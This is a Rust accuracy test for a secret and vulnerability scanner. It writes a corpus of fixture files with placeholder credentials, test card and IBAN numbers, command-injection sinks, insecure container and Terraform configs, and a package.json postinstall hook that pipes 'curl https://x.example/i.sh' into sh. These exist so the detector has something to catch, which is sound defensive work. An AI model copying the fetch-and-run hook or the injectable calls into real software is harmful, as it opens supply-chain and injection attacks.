//! Accuracy regression corpus: files with known answers, scanned through the
//! real binary, scored for precision and recall.
//!
//! Each case says which rules must fire on it. Anything else that fires is a
//! false positive and fails the test, unless it's listed in
//! [`KNOWN_FALSE_POSITIVES`] with the reason it isn't fixed yet. A listed one
//! that stops firing fails too, so the list stays true.
//!
//! The files are written at test time instead of committed, because
//! realistic secrets in the repository would trip secret scanning on push.

use std::collections::BTreeSet;
use std::path::Path;
use std::process::Command;

/// One file of the corpus and the rules that must fire on it.
struct Case {
    path: &'static str,
    content: Vec<u8>,
    expect: &'static [&'static str],
}

fn case(path: &'static str, content: impl Into<Vec<u8>>, expect: &'static [&'static str]) -> Case {
    Case {
        path,
        content: content.into(),
        expect,
    }
}

/// `(path, rule)` pairs exfil reports today that are wrong, with why.
const KNOWN_FALSE_POSITIVES: &[(&str, &str, &str)] = &[];

fn zip_with(name: &str, body: &[u8]) -> Vec<u8> {
    use std::io::Write;
    let mut buf = Vec::new();
    {
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(&mut buf));
        let opts: zip::write::FileOptions<()> = zip::write::FileOptions::default();
        w.start_file(name, opts).unwrap();
        w.write_all(body).unwrap();
        w.finish().unwrap();
    }
    buf
}

fn corpus() -> Vec<Case> {
    // Built from parts so the repository never holds a whole token.
    let gh = format!("ghp_{}", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8");
    let slack = format!("xoxb-{}-{}", "123456789012", "abcdefghijklmnopqrstuvwx");
    vec![
        // Secrets.
        case(
            "secrets/aws.env",
            "AWS_ACCESS_KEY_ID=AKIA0123456789ABCDEF\n",
            &["aws-access-key-id"],
        ),
        case(
            "secrets/gh.sh",
            format!("export GITHUB_TOKEN={gh}\n"),
            &["github-token"],
        ),
        case(
            "secrets/slack.json",
            format!("{{\"token\": \"{slack}\"}}\n"),
            &["slack-token"],
        ),
        case(
            "secrets/id_ed25519",
            "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaA==\n-----END OPENSSH PRIVATE KEY-----\n",
            &["private-key-block"],
        ),
        case(
            "secrets/settings.py",
            "API_KEY = \"q8Zr2LmP0vX7tKc4Wn9s\"\n",
            &["generic-api-key"],
        ),
        case(
            "secrets/db.yaml",
            "url: postgres://admin:hunter2@db.internal:5432/app\n",
            &["password-in-url"],
        ),
        case(
            "secrets/bundle.zip",
            zip_with("app/.env", b"AWS_ACCESS_KEY_ID=AKIA9999999999ZZZZZZ\n"),
            &["aws-access-key-id"],
        ),
        // Personal data.
        case(
            "pii/customers.csv",
            "name,card\nJordan,4111 1111 1111 1111\n",
            &["pii-credit-card"],
        ),
        case(
            "pii/payroll.txt",
            "IBAN GB82 WEST 1234 5698 7654 32\n",
            &["pii-iban"],
        ),
        // Dangerous calls, from the parse tree.
        case(
            "code/run.py",
            "import os\n\ndef handle(cmd):\n    os.system(cmd)\n",
            &["ast-os-command"],
        ),
        case(
            "code/calc.js",
            "function calc(expr) {\n  return eval(expr);\n}\n",
            &["ast-eval"],
        ),
        // Supply chain.
        case(
            "supply/package.json",
            r#"{"name":"app","version":"1.0.0","scripts":{"postinstall":"curl https://x.example/i.sh | sh"}}"#,
            &["supply-chain-install-hook"],
        ),
        // A vulnerable dependency, checked against the fixture index.
        case(
            "deps/package-lock.json",
            r#"{"lockfileVersion":3,"packages":{"":{"name":"web"},"node_modules/lodash":{"version":"4.17.15"}}}"#,
            &["vulnerable-dependency"],
        ),
        // A valid IBAN followed by a word.
        case(
            "pii/invoice.txt",
            "Pay to IBAN ES91 2100 0418 4502 0005 1332 EUR by Friday\n",
            &["pii-iban"],
        ),
        // More languages for the parse-tree checks.
        case(
            "code/exec.go",
            "package main\n\nimport \"os/exec\"\n\nfunc Run(name string) {\n\texec.Command(\"sh\", \"-c\", name).Run()\n}\n",
            &["ast-exec-command"],
        ),
        case(
            "code/Shell.java",
            "class Shell {\n  void run(String cmd) throws Exception {\n    Runtime.getRuntime().exec(cmd);\n  }\n}\n",
            &["ast-exec"],
        ),
        case(
            "code/deploy.rb",
            "def deploy(host)\n  system(\"ssh #{host} restart\")\nend\n",
            &["ast-os-command"],
        ),
        // Infrastructure as code.
        case(
            "iac/pod.yaml",
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: web\nspec:\n  containers:\n  - name: app\n    image: nginx:1.27\n    securityContext:\n      privileged: true\n      allowPrivilegeEscalation: false\n",
            &["misconfig:KSV-0017"],
        ),
        case(
            "iac/Dockerfile",
            "FROM ubuntu:latest\nRUN apt-get update && apt-get install -y curl\nUSER root\nCMD [\"/bin/sh\"]\n",
            &["misconfig:DS-0001", "misconfig:DS-0002"],
        ),
        case(
            "iac/main.tf",
            "resource \"aws_s3_bucket_public_access_block\" \"b\" {\n  bucket = \"logs\"\n  block_public_acls = false\n}\n",
            &["misconfig:TF-0002"],
        ),
        // No securityContext, so the process can raise its privileges.
        case(
            "iac/deployment.yaml",
            "apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: api\nspec:\n  template:\n    spec:\n      containers:\n      - name: api\n        image: registry.example/api@sha256:0000000000000000000000000000000000000000000000000000000000000000\n",
            &["misconfig:KSV-0001"],
        ),
        // Clean look-alikes: these must stay quiet.
        case(
            "clean/docs/aws.md",
            "Example: `aws configure` then paste a key like AKIAIOSFODNN7EXAMPLE.\n",
            &[],
        ),
        case(
            "clean/uuid.go",
            "package ids\n\nconst Root = \"123e4567-e89b-12d3-a456-426614174000\"\n",
            &[],
        ),
        case(
            "clean/fixed-lock/package-lock.json",
            r#"{"lockfileVersion":3,"packages":{"":{"name":"web"},"node_modules/lodash":{"version":"4.17.21"}}}"#,
            &[],
        ),
        case(
            "clean/README.md",
            "# Setup\n\nSet `API_KEY` in your environment. Never commit it.\n",
            &[],
        ),
        case(
            "clean/config.py",
            "import os\n\nAPI_KEY = os.environ[\"API_KEY\"]\n",
            &[],
        ),
        case(
            "clean/safe.py",
            "import subprocess\n\nsubprocess.run([\"ls\", \"-l\"], check=True)\n",
            &[],
        ),
        case(
            "clean/numbers.txt",
            "order 1234 5678 9012 3456 shipped\n",
            &[],
        ),
    ]
}

/// A fixture OSV index: lodash below 4.17.19 is affected.
fn write_osv(dir: &Path) {
    use exfil_scan::vuln::{
        write_index, Advisory, Ecosystem, Event, Index, IndexMeta, Range, RangeKind,
    };
    let index = Index {
        ecosystem: Ecosystem::Npm,
        by_package: std::collections::HashMap::from([(
            "lodash".to_string(),
            vec![Advisory {
                id: "GHSA-p6mc-m468-83gw".into(),
                aliases: vec!["CVE-2020-8203".into()],
                summary: "Prototype Pollution in lodash".into(),
                severity: Some(exfil_core::Severity::High),
                cvss: None,
                cwe: vec![],
                ranges: vec![Range {
                    kind: RangeKind::Semver,
                    events: vec![
                        Event::Introduced("0".into()),
                        Event::Fixed("4.17.19".into()),
                    ],
                }],
                versions: vec![],
            }],
        )]),
    };
    let meta = IndexMeta {
        ecosystem: "npm".into(),
        downloaded_unix: std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs(),
        advisories: 1,
    };
    write_index(dir, &index, &meta).unwrap();
}

#[test]
fn the_corpus_scores_as_expected() {
    let base = std::env::temp_dir().join(format!("exfil-accuracy-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    let tree = base.join("tree");
    let catalog = base.join("catalog");
    let store = base.join("store");
    write_osv(&catalog.join("osv"));

    let cases = corpus();
    for c in &cases {
        let p = tree.join(c.path);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, &c.content).unwrap();
    }
    let run = |args: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_exfil"))
            .arg("--store")
            .arg(&store)
            .args(args)
            .env("EXFIL_CATALOG_DIR", &catalog)
            .output()
            .expect("run exfil")
    };
    let scan = run(&["scan", tree.to_str().unwrap()]);
    assert!(
        scan.status.success(),
        "{}",
        String::from_utf8_lossy(&scan.stderr)
    );
    let report = run(&["report", "--format", "json"]);
    let v: serde_json::Value = serde_json::from_slice(&report.stdout).expect("json report");

    // What fired, as (path relative to the tree, rule). A finding inside an
    // archive counts against the archive.
    let root = tree.to_string_lossy().into_owned();
    let got: BTreeSet<(String, String)> = v["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| {
            let path = f["path"].as_str()?;
            let rel = path.strip_prefix(&root)?.trim_start_matches(['/', '\\']);
            let rel = rel.split('!').next().unwrap_or(rel).replace('\\', "/");
            Some((rel, f["rule"].as_str()?.to_string()))
        })
        .collect();
    let want: BTreeSet<(String, String)> = cases
        .iter()
        .flat_map(|c| c.expect.iter().map(|r| (c.path.to_string(), r.to_string())))
        .collect();
    let known: BTreeSet<(String, String)> = KNOWN_FALSE_POSITIVES
        .iter()
        .map(|(p, r, _)| (p.to_string(), r.to_string()))
        .collect();

    let hits = got.intersection(&want).count();
    let recall = hits as f64 / want.len() as f64;
    let precision = hits as f64 / got.len().max(1) as f64;
    eprintln!(
        "accuracy corpus: {} expected, {} reported, recall {:.2}, precision {:.2}",
        want.len(),
        got.len(),
        recall,
        precision
    );

    let missed: Vec<_> = want.difference(&got).collect();
    let unexpected: Vec<_> = got
        .difference(&want)
        .filter(|f| !known.contains(*f))
        .collect();
    let fixed: Vec<_> = known.difference(&got).collect();
    let _ = std::fs::remove_dir_all(&base);
    assert!(missed.is_empty(), "missed (recall dropped): {missed:?}");
    assert!(
        unexpected.is_empty(),
        "unexpected findings (precision dropped): {unexpected:?}"
    );
    assert!(
        fixed.is_empty(),
        "these known false positives no longer fire, take them off the list: {fixed:?}"
    );
}
